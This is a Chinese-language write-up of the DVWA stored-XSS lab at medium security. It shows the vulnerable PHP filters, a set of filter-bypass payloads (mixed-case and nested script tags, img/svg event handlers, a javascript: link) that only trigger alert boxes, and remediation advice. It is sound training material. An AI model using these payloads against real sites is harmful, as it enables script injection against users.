# DVWA XSS存储型 Medium

# 环境

http://127.0.0.1/dvwa/vulnerabilities/xss_s/
Security Level: medium（小皮面板部署）

# 请求

POST 提交，注入点**从 Message 挪到了 Name 字段**：

```http
POST /dvwa/vulnerabilities/xss_s/ HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=xxx; security=medium
Content-Type: application/x-www-form-urlencoded

txtName=<payload>&mtxMessage=1&btnSign=Sign+Guestbook
```

后端源码（Medium）：

```php
$message = strip_tags( addslashes( $message ) );   // Message：剥掉所有 HTML 标签
$message = ((strlen($message) > 50) ? substr( $message, 0, 50)) : $message;  // 截断 50 字
$name = str_replace( '<script>', '', $name );      // Name：只删小写 <script> 字样
```

关键变化：**Message 被 strip_tags 剥掉全部标签**，走不通了；
**Name 只做小写 `<script>` 替换**——注入点必须换到 Name 字段。
（addslashes 只在入库时转义引号，不影响页面回显。）

# Payload
```
<ScRiPt>alert(1)</ScRiPt>
#→ 大小写混淆：str_replace 只匹配全小写，混写即可绕过
<scr<script>ipt>alert(document.domain)</script>
#→ 嵌套绕过：删掉中间小写 <script> 后 <scr+ipt 拼回完整标签，实际弹窗显示 dvwa（本关验证）
<img src=x onerror=alert('1')>
#→ 换标签：onerror 事件执行 JS，payload 里没有 script 字样
<svg onload=alert('1')>
#→ 同理 svg 标签，onload 事件直接执行
<a href="javascript:alert('Hacker')">点击</a>
#→ JavaScript 伪协议：href 里直接写 JS，受害者点链接才触发（存储型里少见的需要交互的变体）
<sCr
iPt>al ert('XSS
')</scRipt>
#→ 长字符串分割思路演示：注意换行会中断标签名，浏览器不解析为 script，实际不触发；有效变体需保证标签内无换行
```

# 关键响应
```text
Message 字段提交任何标签 → 被 strip_tags 剥光，回显纯文本（此路不通）
Name: <ScRiPt> / <scr<script>ipt> → 弹窗（嵌套版弹 dvwa，即 document.domain）
Name: <img onerror> / <svg onload> → 弹窗"1"
```

# 总结

- Medium 的防护是"**一字段一刀切、一字段黑名单**"：Message 被 strip_tags 全剥（此路彻底封死），Name 只删小写 `<script>` 字样——绕过空间全部集中在 Name 字段。
- 绕过技巧：大小写混淆、嵌套恶意标签（双写拼回）、换用 img/svg 事件标签、JavaScript 伪协议（a href）。
- 进阶思路（材料记录）：长字符串分割、混合编码攻击——注意换行会中断 HTML 标签名，分割要在属性值/字符串内部做，不能拆标签名本身。
- 根本问题不变：**输出没有做 HTML 编码**，Name 的黑名单过滤注定漏。

# 修复建议

1. **输出编码（根本修复）**：name 和 message 回显前都做 `htmlspecialchars(..., ENT_QUOTES, 'UTF-8')`——本关漏就漏在 name 只删标签不编码。
2. **两个字段同等对待**：name 不能只做 str_replace 黑名单，message 也不能只靠 strip_tags，统一用输出编码兜底。
3. **HttpOnly**：会话 Cookie 加 HttpOnly，`document.cookie` 读不到。
4. **CSP**：`script-src 'self'` 禁内联脚本；`javascript:` 伪协议链接也会被现代浏览器/CSP 拦截。
5. **服务端白名单校验**：name 只允许字母数字，入口挡掉尖括号。